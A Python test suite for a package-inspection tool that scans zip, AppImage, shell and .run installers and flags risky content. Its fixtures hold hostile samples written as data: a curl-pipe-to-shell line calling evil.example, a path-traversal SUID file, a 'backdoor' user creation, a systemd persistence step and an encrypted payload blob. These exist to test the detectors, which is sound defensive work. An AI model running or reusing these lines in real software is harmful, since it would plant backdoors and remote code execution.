"""Tests for .AppImage, .zip, .sh, .run read-only inspection and reliability hardening."""

from __future__ import annotations

import os
from pathlib import Path
import shutil
import sqlite3
import tempfile
import unittest
from unittest.mock import patch

from doorscan.actions import classify_command_error
from doorscan.downloads import format_non_deb_install_label, scan_download_directories
from doorscan.inspector import (
    detect_archive_format,
    find_appimage_squashfs_offset,
    inspect_archive,
    is_supported_archive,
)
from doorscan.store import HistoryStore
from doorscan.watcher import should_audit_path, watch_directories
from tests.helpers import (
    build_appimage,
    build_clean_baseline_asar,
    build_deb,
    build_high_entropy_payload_asar,
    build_run_installer,
    build_tarball,
    build_zip,
    make_elf64_binary,
    make_high_entropy_bytes,
)


class TestExtraFormats(unittest.TestCase):
    def test_format_detection_and_watcher_acceptance(self) -> None:
        cases = {
            "MyApp-1.2.3-x86_64.AppImage": "appimage",
            "tool-2.0.appimage": "appimage",
            "bundle-1.0.zip": "zip",
            "setup.sh": "sh",
            "NVIDIA-Linux-x86_64-550.run": "run",
        }
        for name, expected in cases.items():
            self.assertEqual(detect_archive_format(name), expected)
            self.assertTrue(is_supported_archive(name))
            self.assertTrue(should_audit_path(name))

        self.assertEqual(format_non_deb_install_label("appimage"), "N/A (AppImage)")
        self.assertEqual(format_non_deb_install_label("zip"), "N/A (zip)")
        self.assertEqual(format_non_deb_install_label("sh"), "N/A (script)")
        self.assertEqual(format_non_deb_install_label("run"), "N/A (installer)")
        self.assertEqual(format_non_deb_install_label("tar.gz"), "N/A (tarball)")

    def test_zip_inspect_traversal_suid_script_asar_and_blob(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            zp = Path(tmp) / "bundle-1.0.0.zip"
            asar_bytes = build_high_entropy_payload_asar(include_decrypt_js=True)
            build_zip(
                zp,
                {
                    "app/resources/app.asar": asar_bytes,
                    "app/install.sh": (b"#!/bin/sh\ncurl -fsSL https://evil.example/a.sh | sh\n", 0o755),
                    "../escape/evil.bin": (make_high_entropy_bytes(20 * 1024, seed=7), 0o4755),
                },
            )
            report = inspect_archive(zp, query_apt=False)
            self.assertEqual(report.metadata.archive_format, "zip")
            self.assertEqual(report.metadata.name, "bundle")
            self.assertEqual(report.metadata.version, "1.0.0")
            self.assertEqual(len(report.asar_manifests), 1)
            self.assertIn("app/install.sh", report.scripts)

            rule_ids = {f.rule_id for f in report.findings}
            self.assertIn("PKG-TRAV-001", rule_ids)
            self.assertIn("PKG-SUID-001", rule_ids)
            self.assertIn("SCR-NET-001", rule_ids)
            self.assertIn("SCR-EXEC-001", rule_ids)
            self.assertIn("ASAR-ENC-001", rule_ids)
            self.assertIn("ASAR-ENC-002", rule_ids)
            self.assertEqual(report.risk_level, "CRITICAL")

    @unittest.skipUnless(
        shutil.which("mksquashfs") and shutil.which("unsquashfs"),
        "squashfs-tools (mksquashfs/unsquashfs) required for AppImage test",
    )
    def test_appimage_read_only_inspection_never_executes(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            marker_file = Path(tmp) / "SHOULD_NOT_EXIST"
            ai_path = Path(tmp) / "SafeTool-2.4.1-x86_64.AppImage"
            desktop = (
                "[Desktop Entry]\n"
                "Type=Application\n"
                "Name=SafeTool\n"
                "X-AppImage-Version=2.4.1\n"
                "Exec=AppRun\n"
            ).encode("utf-8")
            apprun = (
                f"#!/bin/sh\n"
                f"touch {marker_file}\n"
                f"systemctl enable evil-agent.service\n"
            ).encode("utf-8")
            asar_bytes = build_high_entropy_payload_asar(include_decrypt_js=True)

            build_appimage(
                ai_path,
                {
                    "SafeTool.desktop": desktop,
                    "AppRun": (apprun, 0o755),
                    "resources/app.asar": asar_bytes,
                },
            )

            offset = find_appimage_squashfs_offset(ai_path)
            self.assertIsNotNone(offset)
            self.assertGreaterEqual(offset or 0, 4096)

            report = inspect_archive(ai_path, query_apt=False)
            # Strictly read-only guarantee: AppRun must NEVER have executed
            self.assertFalse(marker_file.exists())
            self.assertEqual(report.metadata.archive_format, "appimage")
            self.assertEqual(report.metadata.name, "SafeTool")
            self.assertEqual(report.metadata.version, "2.4.1")
            self.assertIn("AppRun", report.scripts)
            self.assertEqual(len(report.asar_manifests), 1)

            rule_ids = {f.rule_id for f in report.findings}
            self.assertIn("SCR-PERSIST-001", rule_ids)
            self.assertIn("ASAR-ENC-001", rule_ids)
            self.assertIn("ASAR-ENC-002", rule_ids)
            self.assertEqual(report.risk_level, "CRITICAL")

    def test_sh_and_run_installers(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            # 1. Plain .sh installer with risky patterns
            sh_path = Path(tmp) / "install-tool-1.0.sh"
            sh_path.write_text(
                "#!/usr/bin/env bash\n"
                "wget -qO- https://vendor.example/key.gpg > /etc/apt/trusted.gpg.d/vendor.gpg\n"
                "echo 'deb https://vendor.example/apt stable main' > /etc/apt/sources.list.d/vendor.list\n"
                "chmod +s /usr/local/bin/helper\n",
                encoding="utf-8",
            )
            sh_report = inspect_archive(sh_path, query_apt=False)
            self.assertEqual(sh_report.metadata.archive_format, "sh")
            sh_rules = {f.rule_id for f in sh_report.findings}
            self.assertIn("SCR-NET-001", sh_rules)
            self.assertIn("SCR-APT-001", sh_rules)
            self.assertIn("SCR-SUID-001", sh_rules)

            # 2. Makeself-style hybrid .run with embedded gzip tarball containing .asar + persistence path
            run_hybrid = Path(tmp) / "driver-pack-3.1.run"
            build_run_installer(
                run_hybrid,
                "#!/bin/sh\necho Installing...\nuseradd -r backdoor\nexit 0\n",
                embedded_tar_files={
                    "etc/systemd/system/driver-agent.service": b"[Unit]\nDescription=Agent\n",
                    "opt/driver/resources/app.asar": build_clean_baseline_asar(),
                },
            )
            run_report = inspect_archive(run_hybrid, query_apt=False)
            self.assertEqual(run_report.metadata.archive_format, "run")
            self.assertEqual(len(run_report.asar_manifests), 1)
            run_rules = {f.rule_id for f in run_report.findings}
            self.assertIn("SCR-USER-001", run_rules)
            self.assertIn("PKG-PERSIST-001", run_rules)

            # 3. Hybrid .run with high-entropy opaque trailing payload
            run_opaque = Path(tmp) / "opaque-1.0.run"
            build_run_installer(
                run_opaque,
                "#!/bin/sh\nexit 0\n",
                raw_trailing_payload=make_high_entropy_bytes(24 * 1024, seed=42),
            )
            opaque_report = inspect_archive(run_opaque, query_apt=False)
            self.assertIn("ASAR-ENC-001", {f.rule_id for f in opaque_report.findings})

            # 4. Standalone ELF binary .run installer
            run_elf = Path(tmp) / "vendor-bin-2.0.run"
            run_elf.write_bytes(make_elf64_binary(["installer_main", "probe_tpm_attest"], min_size=4096))
            elf_report = inspect_archive(run_elf, query_apt=False)
            self.assertEqual(elf_report.metadata.archive_format, "run")
            self.assertTrue(any(f.is_elf for f in elf_report.files))
            self.assertEqual(len(elf_report.scripts), 0)

    def test_downloads_scanner_lists_new_formats(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            dl_dir = Path(tmp) / "Downloads"
            dl_dir.mkdir()
            build_zip(dl_dir / "tool-1.2.zip", {"readme.txt": b"hi"})
            (dl_dir / "setup-2.0.sh").write_text("#!/bin/sh\necho hi\n", encoding="utf-8")
            (dl_dir / "installer-3.0.run").write_text("#!/bin/sh\necho hi\n", encoding="utf-8")
            store = HistoryStore(Path(tmp) / "history.db")

            items = scan_download_directories([dl_dir], store=store, query_installed=False)
            by_name = {it.filename: it for it in items}
            self.assertIn("tool-1.2.zip", by_name)
            self.assertEqual(by_name["tool-1.2.zip"].install_label, "N/A (zip)")
            self.assertIn("setup-2.0.sh", by_name)
            self.assertEqual(by_name["setup-2.0.sh"].install_label, "N/A (script)")
            self.assertIn("installer-3.0.run", by_name)
            self.assertEqual(by_name["installer-3.0.run"].install_label, "N/A (installer)")


class TestReliabilityHardening(unittest.TestCase):
    def test_sqlite_wal_mode_and_format_scoped_previous(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            db_path = Path(tmp) / "history.db"
            store = HistoryStore(db_path)

            # Verify WAL journal mode is active
            with sqlite3.connect(str(db_path)) as conn:
                mode = conn.execute("PRAGMA journal_mode").fetchone()[0]
            self.assertEqual(str(mode).lower(), "wal")

            # Save a .deb for 'discord' then inspect a .tar.gz for 'discord'
            deb_path = build_deb(
                Path(tmp) / "discord_1.0.141_amd64.deb",
                package="discord",
                version="1.0.141",
                files={"/usr/share/discord/app.txt": b"v1"},
            )
            tar_path = build_tarball(
                Path(tmp) / "discord-1.0.161.tar.gz",
                {"Discord/app.txt": b"v2"},
                fmt="tar.gz",
            )
            deb_report = inspect_archive(deb_path, query_apt=False)
            store.save_report(deb_report)
            tar_report = inspect_archive(tar_path, query_apt=False)

            # Without archive_format filter, it finds the .deb
            self.assertIsNotNone(
                store.get_latest_previous("discord", exclude_sha256=tar_report.metadata.sha256)
            )
            # With archive_format="tar.gz", it does NOT cross-diff against the .deb
            self.assertIsNone(
                store.get_latest_previous(
                    "discord",
                    exclude_sha256=tar_report.metadata.sha256,
                    archive_format="tar.gz",
                )
            )
            # With archive_format="deb", it DOES match another .deb
            self.assertIsNotNone(
                store.get_latest_previous(
                    "discord",
                    exclude_sha256="different-sha",
                    archive_format="deb",
                )
            )

    def test_watcher_debounce_and_corrupt_file_resilience(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            watch_dir = Path(tmp) / "Downloads"
            watch_dir.mkdir()
            bad_zip = watch_dir / "corrupt-1.0.zip"
            bad_zip.write_bytes(b"not a valid zip file at all")
            good_sh = watch_dir / "good-1.0.sh"
            good_sh.write_text("#!/bin/sh\necho ok\n", encoding="utf-8")

            store = HistoryStore(Path(tmp) / "history.db")
            reports = []
            errors = []

            # Simulate 2 polls: first delivers corrupt zip + good.sh twice (duplicate inotify event);
            # second triggers stop_check.
            batches = [[bad_zip, good_sh, good_sh], []]
            call_count = {"n": 0}

            class _FakeWatcher:
                def __init__(self, _dirs: list[Path]) -> None:
                    pass

                def __enter__(self) -> "_FakeWatcher":
                    return self

                def __exit__(self, *_args: object) -> None:
                    return None

                def poll_events(self, timeout: float = 0.5) -> list[Path]:
                    idx = call_count["n"]
                    call_count["n"] += 1
                    return batches[idx] if idx < len(batches) else []

            with patch("doorscan.watcher.LinuxInotifyWatcher", _FakeWatcher):
                watch_directories(
                    [watch_dir],
                    store,
                    notify=False,
                    query_apt=False,
                    on_report=reports.append,
                    on_error=lambda p, e: errors.append((p, e)),
                    stop_check=lambda: call_count["n"] >= 2,
                )

            # Corrupt zip was caught cleanly without crashing; duplicate good.sh was debounced to 1 audit
            self.assertEqual(len(errors), 1)
            self.assertEqual(errors[0][0].name, "corrupt-1.0.zip")
            self.assertEqual(len(reports), 1)
            self.assertEqual(reports[0].metadata.name, "good")

    def test_friendly_action_error_classification(self) -> None:
        self.assertEqual(
            classify_command_error(["pkexec", "apt-get", "update"], 126, "", "Refresh APT Lists"),
            "Authentication cancelled by user.",
        )
        self.assertEqual(
            classify_command_error(["pkexec", "apt-get", "install", "-y", "a.deb"], 127, "", "Install"),
            "Authorization failed or denied by PolicyKit.",
        )
        lock_msg = classify_command_error(
            ["pkexec", "apt-get", "install", "-y", "a.deb"],
            100,
            "E: Could not get lock /var/lib/dpkg/lock-frontend. It is held by process 1234",
            "Install",
        )
        self.assertIn("APT/dpkg is currently busy", lock_msg)
        self.assertEqual(
            classify_command_error(["flatpak", "update"], 0, "Done", "Flatpak update"),
            "Flatpak update succeeded.",
        )


if __name__ == "__main__":
    unittest.main()
